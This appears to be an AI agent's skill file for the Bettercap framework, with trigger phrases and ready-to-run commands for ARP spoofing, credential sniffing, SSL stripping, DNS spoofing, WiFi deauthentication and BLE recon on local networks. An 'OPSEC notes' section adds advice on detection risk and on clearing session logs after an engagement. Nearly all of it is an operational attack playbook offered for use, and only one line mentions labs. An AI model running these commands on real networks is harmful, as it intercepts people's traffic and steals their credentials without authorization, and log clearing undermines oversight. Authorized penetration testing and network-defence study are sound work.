---
name: "bettercap-mitm"
description: "Perform MITM, ARP spoofing, credential sniffing, and network recon with Bettercap on LAN segments."
tags: ["red-team", "network", "mitm", "credential-capture", "recon"]
---
# bettercap-mitm
Modular, extensible network attack framework for ARP spoofing, MITM, credential sniffing, WiFi attacks, BLE recon, and HTTP/HTTPS interception.

## When to use
- "ARP spoof" / "MITM attack" / "sniff credentials on LAN" / "intercept HTTP"
- Man-in-the-middle attack on local network segment
- Capturing credentials from cleartext protocols (HTTP, FTP, Telnet)
- WiFi deauth and credential capture
- Network recon and host discovery on LAN
- SSL stripping on unprotected connections

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\Network_Exploits\bettercap\bettercap.exe`
- Requires network interface access (admin/elevated privileges)
- WinPcap or Npcap required on Windows for packet capture
- ⚠️ ARP spoofing is highly visible in network logs and IDS
- Linux preferred for bettercap (more stable, better driver support)

## Core commands

```powershell
# Set path
$bc = "D:\GoBag\09_SOFTWARE\Security_Tools\Network_Exploits\bettercap\bettercap.exe"

# Launch interactive console
& $bc -iface Ethernet0

# Launch with specific interface
& $bc -iface "Wi-Fi"

# Launch with caplet (script file)
& $bc -iface Ethernet0 -caplet C:\temp\mitm.cap

# --- INTERACTIVE CONSOLE COMMANDS ---

# Network discovery (host scan)
# net.probe on
# net.show

# ARP Spoof (MITM between victim and gateway)
# set arp.spoof.targets 192.168.1.50    (victim IP)
# set arp.spoof.fullduplex true          (bidirectional MITM)
# arp.spoof on

# Enable IP forwarding (route packets after spoofing)
# set arp.spoof.internal true
# net.packet.queue.size 4096

# HTTP credential sniffer
# set net.sniff.verbose true
# net.sniff on

# HTTPS downgrade (SSL strip)
# set https.proxy.sslstrip true
# https.proxy on

# HTTP proxy (intercept and modify HTTP)
# http.proxy on

# DNS spoofing (redirect domains to attacker)
# set dns.spoof.domains target.com,*.target.com
# set dns.spoof.address 192.168.1.50
# dns.spoof on

# --- CAPLET (script) EXAMPLE ---
# Save as C:\temp\mitm.cap:
# net.probe on
# sleep 5
# net.show
# set arp.spoof.targets 192.168.1.100
# set arp.spoof.fullduplex true
# arp.spoof on
# net.sniff on

# Run the caplet
& $bc -iface Ethernet0 -caplet C:\temp\mitm.cap

# --- WIFI ATTACKS ---

# WiFi recon
# wifi.recon on
# wifi.show

# WiFi deauthentication
# wifi.deauth BSSID_HERE

# --- BLE RECON ---
# ble.recon on
# ble.show

# --- REST API (headless control) ---

# Launch with API enabled
& $bc -iface Ethernet0 -eval "api.rest on"

# Then control via REST:
# curl http://127.0.0.1:8083/api/session -u user:password
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\Network_Exploits\bettercap\`

## OPSEC notes
- ARP spoofing generates gratuitous ARP broadcasts — visible to any IDS/NDR
- Full-duplex spoofing (`fullduplex true`) intercepts both directions — required for credential capture
- SSL stripping only works on HTTP→HTTPS upgrades (HSTS-protected sites are immune)
- If forwarding fails, MITM drops packets and causes connectivity outages — very visible
- Prefer this tool on isolated test networks or in labs
- Logs are stored in bettercap session; clear after engagement
- On Windows, Npcap in "WinPcap Compatible Mode" required

## Keychain keys needed
- None

## Related skills
- responder-poison
- wireshark-capture
- nmap-scan
- impacket-suite
